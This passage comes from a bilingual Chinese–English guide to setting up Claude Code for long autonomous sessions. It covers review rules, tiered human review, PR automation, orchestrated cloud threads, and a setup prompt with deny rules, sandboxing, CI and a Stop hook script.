- 跳过 lock 文件、自动生成的代码，以及 CI 已经检查过的所有内容。
- 代码风格与命名问题属于 Nit (微小建议)，最多只报告五条。
```

```markdown
# Review instructions

Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.

- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.
```

千万别漏掉最后那一条！遇到风格上的微小建议 (Nit)，你作为人类看一眼就能直接忽略，但勤快的 Claude 看到评论后会认真去改代码；一改代码就会产生新提交，新提交又触发新一轮审查，接着又冒出新的微小建议……我们团队曾经有个 PR 就这样在夜里[来回拉锯了五十多轮](https://claude.dev/blog/solving-code-review-at-anthropic/)的审查与修复！

> Make sure you keep that last line. You can just ignore a nit, but Claude will go and fix it, so then there's another commit, and another review, and so on. One of our PRs [went through more than fifty rounds](https://claude.dev/blog/solving-code-review-at-anthropic/) of review and fixes overnight.

**请记住：** 如今我们的 Code Review 在重新审查 PR 时，会只聚焦于最新变动的部分。如果你自己搭建了定制审查流程，也应该让它遵循同样的原则，并限制最大往返轮数。

> **Keep in mind:** Code Review now focuses on what changed when it reviews a PR again. If you set up your own reviewer, you want it to do the same and limit the number of rounds.

### 分级决定需要多少人工审查

> ### Decide what you review

我们自己究竟还要花多少精力去人工复审，取决于这次改动有多大的风险。对于受信任的提交者，我们团队内部是这样分级的：

> How much we still review ourselves depends on the risk. On our team it looks like this for trusted authors:

| 变更级别 | 需要参与审查的人数 |
| :--- | :--- |
| 小幅改动，如文档或文案调整 | 0 人 (只要自动审查与安全检查全绿即可) |
| 常规产品功能改动 | 1 人 (发起该任务的人即可) |
| 风险极高的核心改动 | 2 人 |

> | Change | People who review it |
> |---|---|
> | Smaller changes, like docs or copy | None, once the automated review and security checks are green |
> | Ordinary product changes | One, and that can be whoever prompted it |
> | The riskiest ones | Two |

千万别让提交修改的那一方自己决定它属于哪一档风险，否则高风险改动很可能会阴差阳错跳过了双人审查。正确的做法是把所有高风险文件路径也一并写进 `CODEOWNERS`。

> You don't want the author to pick which one it is, because then a risky change could skip that review. So list your risky paths in CODEOWNERS as well.

**动手试试：** 你可以翻出最近合并的十个 PR，逐一对照看看它们分别属于上面哪一档。而那些风险最高的 PR 里改过的文件，刚好就是一份现成的高风险路径清单起点。

> **Try it:** You can go through your last ten merged PRs and see which of these three they'd be. The files in the riskiest ones are a good start for that list.

把一个 PR 的诞生看作三个彼此独立的职责会非常有帮助。虽然这三件事 Claude 全都能帮你做，但在理想情况下，你绝不应该让写代码的那同一个智能体既当运动员又当裁判员。因此，应当像这样拆分开来：

1. **由一个全新会话的智能体负责挑毛病**：因为它没参与编写代码，视角最客观；
2. **由原本负责这个 PR 的智能体来修 Bug**：因为它掌握了全部开发上下文；
3. **由你的分支规则拍板能不能合并**：因为那些铁律早在 PR 诞生之前就已经由你定死了。

> It helps to think of a PR as three separate jobs. Claude can help you with all three, but ideally you don't want the agent that wrote the code to review or approve its own work. So you want to split it up like this:
> 1. **A fresh agent finds the problems**, since it didn't write the code.
> 2. **The agent working on the PR fixes them**, since it has the context.
> 3. **Your rules decide if the PR can merge**, since you wrote those before that PR existed.

### 处理 PR 开启后的后续反馈

> ### Handle what comes back after the PR opens

就算前面所有步骤都配齐了，PR 打开之后依然免不了有后续收尾工作：某项检查突然挂了，或者团队同事留了评审意见，总得有人回去处理。如果你是在自己电脑上开发，改动做完后直接运行一条 `/ship` 就行。

> Even with all of this set up, there's still that part after the PR opens. A check fails or a review comes in, and someone has to go back to it. So if you're working on your own machine, you can just run `/ship` when you're done with a change.

Claude 随后会自动帮你创建 PR、用 `/code-review` 跑一遍审查，并自动处理后续冒出来的所有状况——无论是测试失败、合并冲突还是队友的修改意见。不过它是在你本地当前的会话里跑的，这意味着你的电脑不能休眠，而且必须一直停留在那个分支上。至于最终能否合并，依然受限于你的 GitHub 分支规则，这一点不会改变。

> Claude then opens the PR, reviews it with `/code-review`, and works on whatever comes back, like a failing check, a merge conflict or a comment from your team. It does that in your own session though, so your laptop has to stay awake and you have to stay on that branch. And what can actually merge is still up to your branch rules, so that part doesn't change.

如果你希望把这套丝滑体验推广到整个团队，管理员可以直接为 GitHub 仓库开启 [Claude Ship](https://code.claude.com/docs/en/claude-ship)，它完整接管了前面提到的那三项职责：由 Code Review 负责找问题，由 PR Steward (Beta) 负责解决冲突和修复问题 (它在设计上绝不越权审批或合并)，再由 Claude Approvals (Beta) 依据仓库里的策略文件来决定是否批准通过。

> If you want this for your whole team, an admin can also turn it on for a GitHub repo with [Claude Ship](https://code.claude.com/docs/en/claude-ship), which covers those same three jobs. Code Review finds the problems, PR Steward (beta) works on them (it's designed not to approve or merge), and Claude Approvals (beta) can approve based on a policy file in your repo.

**请记住：** 该功能面向 Team 和 Enterprise 计划开放，且 PR Steward 与 Approvals 目前均处于 Beta 阶段。Ship 按 Token 消耗计费，所以使用前请务必先设置消费上限。建议先在观察模式 (Observe Mode) 下启动 Approvals，亲眼确认它的审批行为符合预期后再放开真实审批权，同时别忘了把那份策略文件也加入 `CODEOWNERS`。另外，策略文件中必须有一条规则明确提及 Code Review，否则你的自动代码审查会被停用。还要注意，只要你的策略依赖了 Claude 的代码审查，即便在观察模式下，这部分审查同样会产生 Token 费用。

> **Keep in mind:** This is for Team and Enterprise, and PR Steward and Approvals are in beta. Ship is billed on tokens, so set a spend limit first. Start Approvals in observe mode, so you can see what it would do before you let it approve anything, and put that policy file in CODEOWNERS too. Make sure a rule in that policy names Code Review, because otherwise your automatic reviews stop. If your policy uses Claude's review, that review still gets billed in observe mode.

**具体改造步骤**

1. 你可以先拿一个仓库试点接入自动审查。用 GitHub Action 是最省事的起步方式：运行 `/install-github-app` 并勾选审查工作流。这种方式会把你的 Token 存为仓库密钥，安全级别与你其他的 CI 密钥一致。如果你使用的是 Team 或 Enterprise 计划，也可以由管理员直接开启内置的 Code Review，它会按用量额度计费，记得设好消费上限。
2. 接着把写好的 `REVIEW.md` 合并进主干，并加进 `CODEOWNERS`。由于 Claude 留下的审查意见默认不会卡死合并流程，你还需要开启分支规则里的“所有评审对话必须标记为已解决 (Require conversation resolution)”。
3. 对于规模较大的改动，甚至可以在正式开 PR 之前就先在本地跑一轮预审。这会多消耗一些订阅额度，所以小改动没必要这么干。你可以把下面这段加进你的 `prompt.txt`：

> **What to change**
> 1. You can start with a reviewer on just one repo. The GitHub Action is an easy way to do that, so run `/install-github-app` and pick the review workflow. This saves your token as a repository secret, so it's as exposed as your other CI secrets. If you're on Team or Enterprise, an Owner can turn on Code Review instead, which bills to usage credits, so you want to set a spend limit.
> 2. Then merge your `REVIEW.md` and add it to CODEOWNERS. A review from Claude doesn't block a merge by itself, so you also want to require that every conversation is resolved.
> 3. For a bigger change, you can also get a review before the PR even opens. This does use more of your plan, so it's not really worth it for small ones. You can add this to your `prompt.txt`:

```prompt
在正式打开 PR 之前，先派一个子智能体 (Subagent) 带着本次任务目标和代码 Diff，对照默认分支上的 REVIEW.md 进行全面审查并报告所有问题。随后再派另一个子智能体对照源码逐一核实这些发现。

把确实成立的问题全部修掉，其余误报或无需修改的项连同理由一起列在 PR 描述里。跑一轮预审就够了。
```

```prompt
Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code.

Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.
```

4. 难免还是会有个别漏网之鱼溜进线上，所以每隔几周就可以让 Claude 回顾历史记录，把踩过的坑固化成新规则。这一步需要在你自己的本地电脑上跑，因为云端环境不能直接执行 `gh pr`：

> 4. Some bugs will still get through, so every few weeks you can have Claude turn those into rules. You do have to run this one on your own machine, because `gh pr` doesn't work in the cloud:

```prompt
我希望堵住同类 Bug 再次漏网的漏洞。请使用 gh 工具翻阅我们最近 50 个已合并 PR 的评审评论和回滚记录，找出在至少两个 PR 中重复出现过的同类问题。

对于其中 CI 或 REVIEW.md 尚未覆盖的问题，请提议一条对应的自动化测试或 Linter 规则；如果工具无法捕捉，就为 REVIEW.md 拟定一行新规则。请附上相关 PR 链接，目前先只给我整理这份清单即可。
```

```prompt
I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them.

For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.
```

**实用贴士**

- 在上述几种审查方式中，Code Review 和 `/code-review` 会自动读取 `REVIEW.md` (而且只认默认分支已合并的版本，防止某个 PR 自己偷偷改规则放水)，而 GitHub Action 版默认不会自动读取它。此外，在 Code Review 中，放宽审查标准类的指令 (比如限制 Nit 数量上限) 只有在你的默认分支受到有效保护时才会生效——如果使用的是 Ruleset，该规则集必须限制强制更新，或者要求必须有在最后一次推送之后获得、且新提交会重置的审批。
- Claude 同样有权限以你的名义把评审对话标记为“已解决”，所以那些没有做任何代码修改就直接被关闭的评论，事后值得抽空看一眼。
- 如果你终端里找不到 `/ship`，先把 Claude Code 升级到最新版。它消耗的是你常规的 Claude Code 额度，且不包含 Approvals 自动批准功能。如果 PR 已经提前打开了，用 `/steward` 可以单独启动盯盘修复部分。还要注意 `/ship` 会顺手提交你工作区里尚未提交的修改 (公开仓库除外) 并以你的名义跑测试，因此运行前先敲一下 `git status` 确认，并且只在你完全信任所有合并权限拥有者的仓库中使用它。

> **Good to know**
> - Of these reviewers, Code Review and `/code-review` read `REVIEW.md` by themselves (the merged version, so a PR can't change its own rules). The Action doesn't. In Code Review, lines that make it less strict, like capping nits, only count when your default branch is protected (a ruleset only counts if it restricts updates, or requires an approval that new commits dismiss or that comes after the last push).
> - Claude can also resolve conversations as you, so it's worth reading the ones that got closed without a fix.
> - If you don't see `/ship`, update Claude Code first. It counts as regular Claude Code usage, and it doesn't include Approvals. If the PR is already open, `/steward` does just the watching part. `/ship` also commits your pending changes (not in a public repo) and runs your tests as you, so check `git status` first and only use it where you trust everyone who can merge.

---

## 让一个主会话去调度其他会话

> ## Let One Session Start the Others

**第 4 部分 (共 4 部分)：多会话编排**

> **Part 4 of 4: Orchestrating**

还有一件事你目前可能仍在亲力亲为，那就是逐个启动这些会话。做到上面这一步，其实你已经处在一个相当理想的状态了——对于什么任务该启动、什么时候算完成，你依然握有完全的控制权。

> There's one more thing you still do yourself, and that's starting all of these sessions. This is already a pretty good place to be. You're still fully in control over what gets started and when you call a task done.

但另一个正在发生的变化是：你连那堆会话都不必亲自一一去开了。你可以只留一个充当**编排器**的主会话。你只需告诉它大目标是什么，它就会自动拆解任务、为每个子任务启动独立会话，并持续追踪各路汇报回来的结果。这样一来，你不需要同时应付八个聊天窗口，只需和这一个主会话对话就够了。

> Another thing that's changed is that you don't have to start all of those sessions yourself either. Instead you have one main session that's really just an orchestrator. You tell it what needs to be done, it splits that up, starts another session for each task, and keeps track of what comes back. So instead of talking to eight sessions, you're talking to one.

<figure class="art-fig art-video"><div class="art-anim-box"><video aria-label="You tell a main session four things that need to be done. It starts a thread for each one, sends back the auth migration because it isn't done, their pull requests all go through CI, and you review what comes out." class="art-anim" data-loop-delay="3000" height="714" muted="" playsinline="" poster="/media/5feb626868559448234b3486be7d7fd1ab1ac7b24225e27241defe91ba6371a4.png" preload="none" src="/media/63d7e0150e5928bb898663d2846f260207998ce98d72c5a7b60c8039ca05220c.mp4" style="width:100%;height:auto" width="1312"></video><img alt="You tell a main session four things that need to be done. It starts a thread for each one, sends back the auth migration because it isn't done, their pull requests all go through CI, and you review what comes out." class="art-anim-still" decoding="async" height="714" loading="lazy" src="/media/5feb626868559448234b3486be7d7fd1ab1ac7b24225e27241defe91ba6371a4.png" style="width:100%;height:auto" width="1312"/></div><figcaption class="cap"></figcaption></figure>

你在 [Claude Code Projects](https://code.claude.com/docs/en/claude-projects) 等功能中已经能看到这种模式了。在那里，主会话被称为**协调器 (Coordinator)**，它会为每个任务拉起一个**线程 (Thread)**。默认情况下，每个线程都在云端自己专属的机器上运行，就绪后向主会话汇报结果，并持续盯防自己打开的 PR。主会话只看汇总报告，不用被每一步琐碎过程刷屏。

> You can already see this in things like [Claude Code Projects](https://code.claude.com/docs/en/claude-projects). There that main session is called the **coordinator**, and it starts a **thread** for each task. By default a thread runs in the cloud on its own machine, reports back when it's ready, and keeps watching its PR. The main session sees those reports, not every step.

**请记住：** Projects 目前仍处于 Beta 阶段并正在分批开放。如果你还没有权限，可以先[加入候补名单](https://claude.com/form/projects) (Team 和 Enterprise 用户可请管理员开启)，或者直接为每个任务手动跑一次 `claude --cloud`。在 `claude --cloud` 下你的拒绝规则和 Hook 全都能生效，只是调度主会话的角色暂时还得由你自己来当。

> **Keep in mind:** Projects are in beta and still rolling out. If you don't have them, you can [join the waitlist](https://claude.com/form/projects) (on Team and Enterprise, ask an Owner to turn them on), or just run `claude --cloud` once per task. Your deny rules and hook even work there, you're just still the main session yourself.

搭好这套架构后，你再也不必为每个小会话从头写一遍提示词了。你只需要一次性写明这个项目的协作规矩，以后每次只需用几句话交代清楚“要做什么”以及“代码里看不出来的背景信息”即可。例如：

> With a setup like this, you also stop writing a prompt for every session. You write down once how work gets done here, and after that you only say what needs to happen, and what Claude can't know from the code. For example:

```prompt
把 Web 应用从 v1 API 迁移走，下个月它就要下线了。完成标准是 Web 应用里再也没有任何地方调用 v1，并且有测试能证明用户依然保持登录态。移动端路由暂时先别动，把这个约定记下来留给后续线程参考。
```

```prompt
Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.
```

整段提示词就这么几句话。Claude 会自己盘算如何拆分任务、拉起对应的线程并追踪进度。从这一刻起，这就是一场持续进行的长对话，后面有新需求随时往里丢就行。

> That's the whole prompt. Claude works out how to split it up, starts the threads and keeps track of them. From there it's one ongoing conversation, so you just send things as they come up.

这套模式的另一大好处是，你再也不用操心上下文窗口管理了，因为系统会自动替你搞定——什么时候该压缩、什么时候该清理，完全不需要你费神。同时，各线程吐出来的 PR 依然要老老实实走完你先前建好的那套 CI 检查，安全底线丝毫不变。

> Another benefit is that we don't have to manage context in this setup, since that's done automatically. So we no longer have to think about when to compact or clear. But the PRs that come out of this still go through that exact same CI, so that part doesn't change.

### 核对线程能从仓库继承哪些配置

> ### Check what a thread gets from your repo

不过要注意，前面我们配置的所有规则并非全都会自动同步到 Project 线程里。云端线程不会读取你仓库里的 `.claude/settings.json`，因此这时候就全靠你的 CI 和代码审查机制来守住最后防线了：

> But not everything we just set up comes along. Cloud threads don't read the `.claude/settings.json` in your repo, so this is where your CI and your review really have to catch it:

| 配置项 | 本地电脑 | 单仓库云端会话 | 云端 Project 线程 |
| :--- | :--- | :--- | :--- |
| 仓库根目录的 `CLAUDE.md` | 支持 | 支持 | 支持 |
| 自动模式 (Auto Mode) | 默认开启 | 通常开启，建议检查下拉菜单 | 默认开启 |
| 仓库内的拒绝规则与 Hook | 支持 | 支持 | 不支持 |
| 仓库内的 Skills | 支持 | 支持 | 通常支持 |
| PR 触发的 CI 检查 | 支持 | 支持 | 支持 |

> | | Your machine | Cloud session, one repo | Project thread in the cloud |
> |---|---|---|---|
> | CLAUDE.md at the root | Yes | Yes | Yes |
> | Auto mode | By default | Usually, but check the dropdown | By default |
> | Deny rules and hooks in your repo | Yes | Yes | No |
> | Skills in your repo | Yes | Yes | Usually |
> | CI on the PR | Yes | Yes | Yes |

好在每个线程都会收到你的项目指令 (Project Instructions)，所以你可以把“宣布完成前自己应当检查哪些项”写进那里。只是别忘了，它本质上依然属于提示词约束，并不具备强制拦截效力。

> Every thread does get your project instructions, so that's a good place to write down what you'd check yourself before calling something done. Just keep in mind that it's still a prompt, so it's not enforced.

**深入了解：** 官方文档列出了[线程究竟会从你的代码仓库继承哪些配置](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories)。如果你希望调整 Claude 运行项目的方式，也可以[直接告诉它](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project)。

> **Learn more:** The docs have the full list of [what threads pick up from your repo](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories). And if you want Claude to run the project differently, you can [just tell it](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project).

### 按定时计划或外部事件自动启动会话

> ### Start a session from a schedule or an event

很多时候，你甚至连第一条触发消息都不用亲自发。如果工作是按固定周期触发的，或者来自某个外部事件——比如有人新开了一个 PR，或者夜间构建失败发来一次 API 回调——你可以配置一个[定时/例行任务 (Scheduled Task)](https://code.claude.com/docs/en/routines)来自动拉起会话。而如果团队协作本身就发生在 Slack 讨论串里，这正是 [Claude Tag](https://claude.com/product/tag) 大显身手的场景。

> Sometimes you don't even have to send that first message. If the work comes in on a schedule or from an event, like a new PR or an API call from a nightly build that failed, a [scheduled task](https://code.claude.com/docs/en/routines) can start the session. And if the work starts in a Slack thread anyway, that's what [Claude Tag](https://claude.com/product/tag) is for.

**动手试试：** 在终端输入 `/schedule`，Claude 就会一步步引导你建好一个定时任务。不过 Scheduled Tasks 目前仍处于研究预览阶段，而 Claude Tag 面向 Team 和 Enterprise 计划提供。

> **Try it:** If you run `/schedule` in your terminal, Claude walks you through setting one up. Scheduled tasks are still in research preview though, and Claude Tag is available on Team and Enterprise.

**具体改造步骤**

1. 线程默认从你的主分支拉取代码启动，所以务必先把 `scripts/check.sh` 和 `verify` 技能合并进去。如果你已经开通了 Projects，现在就可以新建一个 Project 并关联你的仓库。
2. 在 **Project settings (项目设置)** 中选定你前面配好的云端环境。因为这里拒绝规则不生效，所以只给它分配每个线程都能安全使用的域名和密钥；同时由于自动修复在这里默认开启，记得避开那些“发表评论就能触发部署”的仓库。
3. 接着在 **General (常规)** 下填写你的项目全局指令：

> **What to change**
> 1. Threads start from your default branch, so make sure `scripts/check.sh` and your `verify` skill are merged first. Then, if you have Projects, you can create one and add your repo.
> 2. You can pick your cloud environment in **Project settings**. Your deny rules don't count here, so you only want to give it the secrets and hosts that every thread can use. Auto-fix is also on already, so skip repos where a comment can start a deploy.
> 3. Then add your project instructions under **General**:

```prompt
本项目负责 [涵盖范围，以及对应的代码仓库]。

只有当 scripts/check.sh 全部通过，并且你已经严格按照 .claude/skills/verify/SKILL.md 完成真实运行验证时，任务才算完成。汇报完成时请一并附上运行输出。

[列出受保护的测试与关键文件] 属于禁止修改区域，因为它们是检验任务是否过关的标尺。如果发现某条测试本身有误，或者无法访问所需资源，请立即停下来告诉我具体卡点，切勿绕过检查强行凑绿灯。

凡是涉及 [离开仓库边界的操作，例如发布部署或对外发消息]，执行前必须先征询我的确认。完成后请开启一个 PR。
```

```prompt
This project is for [what it covers, and in which repo].

You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back.

[These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it.

Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.
```

4. 现在就可以派发你的第一批任务了。别忘了每一个线程都是一个完整会话，注意留意你的[额度消耗](https://code.claude.com/docs/en/claude-projects#usage-and-cost)。你还可以先让 Claude 拟定线程拆解方案，经你点头后再正式启动，依然稳稳把控全局：

> 4. Now you can send your first tasks. Every thread is a full session, so keep that in mind with regards to your [usage](https://code.claude.com/docs/en/claude-projects#usage-and-cost). You can also have Claude propose some threads before it actually kicks them off, so you're still in control:

```prompt
以下是需要推进的任务清单：
1. [任务 1 内容与原因]。完成标准是 [对应检查项]。
2. [任务 2 内容与原因]。完成标准是 [对应检查项]。它依赖第一个任务，所以请等任务 1 合并后再启动。
请先提出你的线程拆分方案并等我确认放行。同时最多并发运行三个线程，且不要让两个线程同时修改同一批文件。如果有线程汇报完成却没附上检查输出，直接打回让它重跑。
```

```prompt
Here's what needs to happen:
1. [Task and why]. It's done when [check].
2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged.
Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.
```

**实用贴士**

- 你可以为主会话和子线程分别指定不同模型——比如主会话用一个模型，线程用另一个。默认情况下，线程会使用 Opus 运行，以便高效推进你的复杂计划。
- 云端线程默认可以使用你账号下已绑定的所有连接器，所以每次新授权一个连接器时都请留个心眼。
- 如果某个线程在运行中途卡住并请求权限审批，它会暂停在那里等待你的回复，你随时可以点进那个线程界面里审批放行。
- 如果你希望仓储里的拒绝规则和 Hook 依然严格生效，也可以选择[在你自己的电脑上运行线程](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer)。
- 系统里并没有硬性限制线程数量的开关，所以上面那句“最多并发三个”本质上仍然是对主会话提出的一条指令请求。

> **Good to know**
> - You can set the models separately, so one model for the main session, and another one for the threads. By default threads run on Opus, so they can go through your plan quickly.
> - Cloud threads can use all the connectors on your account, so keep that in mind when you connect something new.
> - If a thread asks for permission, it waits until you answer. You can always do that in the thread itself.
> - You can also [run a thread on your own computer](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer) if you want your rules and hooks to apply.
> - There's no setting for the number of threads, so that limit of three is really just a request.

---

## 把更大的任务交给 Claude

> ## Give Claude a Bigger Task

回头看看那些旧的最佳实践，你会发现其实它们一条都没消失，只是全都换了新的“接班人”：

> If you look back at those old best practices, they're all still there, they've just moved:

| 我们过去亲自做的事 | 如今由谁来接管 |
| :--- | :--- |
| 把控方向与引导 | 模型本身 |
| 逐条审批命令 | 自动模式 (Auto Mode) |
| 拦截危险操作 | 拒绝规则与沙盒/云端环境 |
| 验收与质量检查 | 测试、Hook、CI 以及独立审查会话 |
| 启动并协调会话 | 你自己，或者一个负责编排的主会话 |

> | What we used to do | What does it now |
> |---|---|
> | Steering | The model |
> | Approving | Auto mode |
> | Saying no | Your deny rules and the environment |
> | Checking | Your tests, your hooks, CI and a fresh reviewer |
> | Starting sessions | You, or a main session |

过去由我们亲力亲为的几乎所有环节，如今都已经交棒给了模型、运行框架或者隔离环境。我们人类只需负责两头：在最初拍板启动第一个会话，以及在最后把关验收端上来的成果。

> So almost everything we used to do ourselves is now either the model, the harness or the environment. We're still there to start that first one, and to review what comes out.

既然如今的模型已经非常擅长连续数小时独自干活，不妨大胆把更大的任务丢给 Claude，放手让它去跑。前提只有两条：把你的检查关卡和 CI 配得滴水不漏，确保一切测试不过关就绝对合不进主干；把你的运行环境圈得清清楚楚，确保 Claude 只能触及完成任务所必需的资源。然后就去观察会话在哪些地方还会卡壳或找你求助——那里，正是下一个值得自动化接管的环节。

> Since models have gotten much better at working on their own for hours, give Claude big tasks and let it run. Make sure you've set up your checks and CI in a way that nothing gets merged until they pass, and your environment in a way that Claude can only reach what it needs for the task. Then see where your sessions still get stuck or need you, because that's the next thing to hand over.

**动手试试：** 为了让你一步到位轻松上手，你可以从代码仓库根目录启动本地的 Claude Code，然后直接把下面这段超长提示词复制粘贴进去。它会自动盘点你现有的配置、帮你补齐缺口，并在关键决策点逐一向你确认，所以跑这一步的时候记得守在电脑旁配合一下。

> **Try it:** To make it easy to get started, you can paste this prompt into Claude Code on your own machine, from the root of your repo. It checks what you already have, helps you set up what's missing, and asks you some questions along the way, so stick around for this one.

```prompt
# 为长程自主会话配置当前代码仓库

我希望把一项大型任务交给你在云端会话里自主运行几个小时，而我只需要在最后验收并信任你提交回来的 PR。我们的完成标准是：我同意修复的配置缺口都已提交到一个新分支上、你向我实际演示了检查机制能够正常生效，并且给我整理好一份还需要我亲自去做的后续操作清单。

## 一套优秀配置的标准

请将下面这套标准翻译并适配到我当前项目的技术栈。Claude Code 迭代很快，因此请先核对每项配置是否与我本地的 Claude Code 版本及官方文档一致；如果发现本清单与最新官方文档有出入，以官方文档为准并向我说明。

1. **指令规范：** CLAUDE.md 里只保留单看代码看不出来的信息，外加运行测试的精确命令。不写目录导览、不用全大写强调，且每条规则都要写明原因。凡是绝对不能被打破的规则，一律转化为拒绝规则、Hook 或 CI 检查。
2. **自动模式：** 旧的允许规则会绕过分类器，因此不需要的都要删掉。我信任的代码仓库和主机写进 ~/.claude/settings.json 的 `autoMode.environment` 中，并保留 "$defaults"。注意该配置不会从项目仓库读取，也不会同步到云端。
3. **拒绝规则：** 在 .claude/settings.json 中为不可逆操作设置规则：为所有含密钥的被忽略文件添加 Read 规则；为会丢弃未提交修改、合并、发布、部署或删除数据的命令添加 Bash 规则。我个人主目录下的私钥则在我的全局配置里加 Read 规则。切记 Bash 规则只匹配命令的字面文本。
4. **沙盒：** 在我自己的全局配置中设置：`sandbox.enabled` 和 `failIfUnavailable` 设为 true，`allowUnsandboxedCommands` 和 `autoAllowBashIfSandboxed` 设为 false，并为我 Shell 中的每一个 Token 在 `sandbox.credentials.envVars` 中添加 deny 条目。测试需要先备好使用假数据的独立 env 文件。测试运行器绝不放进 `excludedCommands`。原生 Windows 环境跳过此项。
5. **云端环境：** 采用受限 (Limited) 网络访问并仅放行真正需要的域名，安装脚本耗时控制在五分钟以内，测试值设为环境变量，真实密钥仅作为权限最小化的网络密钥配置。
6. **质量检查：** 为首个大任务编写好验收测试并在改动业务代码前交由我审查；在 .claude/skills/verify/SKILL.md 创建真正运行本项目的验证技能；编写能在 Ubuntu 全新克隆仓库中运行、自行拉起所需服务、执行迅速且任一检查失败即报错退出的 scripts/check.sh。
7. **Stop Hook：** 在 .claude/settings.json 中配置 Stop 命令钩子，设置 `"command": "bash"` 及 `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`，并原样复制本提示词末尾的脚本。同时用 Edit 拒绝规则保护 hooks 目录、settings 文件、check.sh 以及验收测试目录。
8. **CI：** 在每个 PR 上运行 check.sh，并补跑那些因太慢而未放进 Hook 的检查。CODEOWNERS 中列出所有决定检查是否通过的文件以及高风险路径。默认分支保护规则要求必须走 PR、通过指定名称的 CI 任务、获得代码所有者批准 (除非我独自开发)、解决所有评审对话且分支保持最新，且对管理员同样生效。部署密钥存放在仅默认分支可用的 GitHub Environment 中。
9. **代码审查：** 为 PR 配置 Claude 审查者，并编写一份简短的 REVIEW.md，写明本仓库的严重故障定义、要求给出文件和行号作为证据、跳过 CI 已检查的内容，并将 Nit 上限设为 5 条。如果是 Team 或 Enterprise 计划，也可接入 Claude Ship，先以观察模式开启 Approvals，把策略文件放进 CODEOWNERS，并确保策略中有一条规则提及 Code Review。
10. **Projects：** 云端线程不会加载仓库的拒绝规则或 Hook，因此必须在项目指令中写清完成标准和禁区边界，剩下的交给 CI 兜底。

## 具体工作流程

**先盘点现状：** 检查我当前的 Claude Code 版本、CLAUDE.md 文件、rules、skills、hooks、.claude/settings.json、测试和 CI 的运行方式、CODEOWNERS 以及默认分支的保护规则 (使用 gh 只读查看)。部分文件可能含有密钥，我不希望它们出现在本次对话记录中，因此不要打开 ~/.claude.json 和任何 .env 文件；对于 ~/.claude/settings.json 和 .claude/settings.local.json，请使用 jq 仅统计键名和规则数量。给我输出一张简短的对照表，列出上述十个要点中我已具备的、缺失的以及不适用的项，并告诉我风险最高的前三个缺口及其原因。

**有疑问先逐个问我：** 对于你查不到的信息，每次只问一个问题并附上你的最佳猜测：我目前使用的是哪种订阅计划、本项目有哪些不可逆操作、哪些路径风险最高、由谁负责代码审查、合并或评论是否会触发部署，以及我最想先交付的第一个任务是什么、它的完成标准是什么。随后提出哪些该修、哪些可跳过。一套我能完全理解的小而美配置，远胜于一套我自己都看不明白的庞大配置。

**在新分支上修复：** 确认我没有未提交的修改后，按风险从高到低依次修复。每做一项修改，先用两句话告诉我它保护我免受什么风险，展示 Diff，经我同意后再提交。把添加拒绝规则放在最后一次性改完提交，因为它们会立即生效并可能拦住你自己的后续编辑。推送代码、GitHub 网页端设置和我本机的全局配置文件留给我自己操作，你只需给我对应的配置片段或操作步骤。如果遇到权限或规则拦截，直接告诉我该怎么做，绝不要试图绕过。

**向我证明它管用：** 在临时目录里全新克隆一份仓库，确保里面没有任何我本地被忽略的文件。亲自运行两次 on-stop.sh，传入 CLAUDE_CODE_REMOTE=true 并将 CLAUDE_PROJECT_DIR 指向那个临时克隆目录：一次按原样运行，另一次故意弄坏一个测试后再运行。向我展示输出日志以及退出码 (应当依次为 0 和 2)，完成后清理掉 /tmp/check.tries。全程仅使用假密钥，绝不执行任何真实发布、推送或部署操作。如果我当前不是在 Ubuntu 上，请改给我一段提示词让我到云端会话里做这项验证。

**最后列出我的下一步清单：** 汇总需要我自己动手执行的命令 (例如 /doctor prompt-audit、/permissions、/auto-mode-setup 和 /install-github-app)、需要在 GitHub 和 claude.ai 上配置的项目、云端环境所需填写的各项值、用于首个任务的 prompt.txt 模板，以及如果我开通了 Projects 所需的项目指令。同时如实告诉我有哪些项你无法代为检查。

## Hook 脚本正文

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# 仅在云端会话中运行
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# 检查通过，允许 Claude 结束会话
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# 连续失败超过三次，放行结束以免无限死循环
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# 把失败原因展示给 Claude 并打回重改
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

```prompt
# Set up this repo for long-running sessions

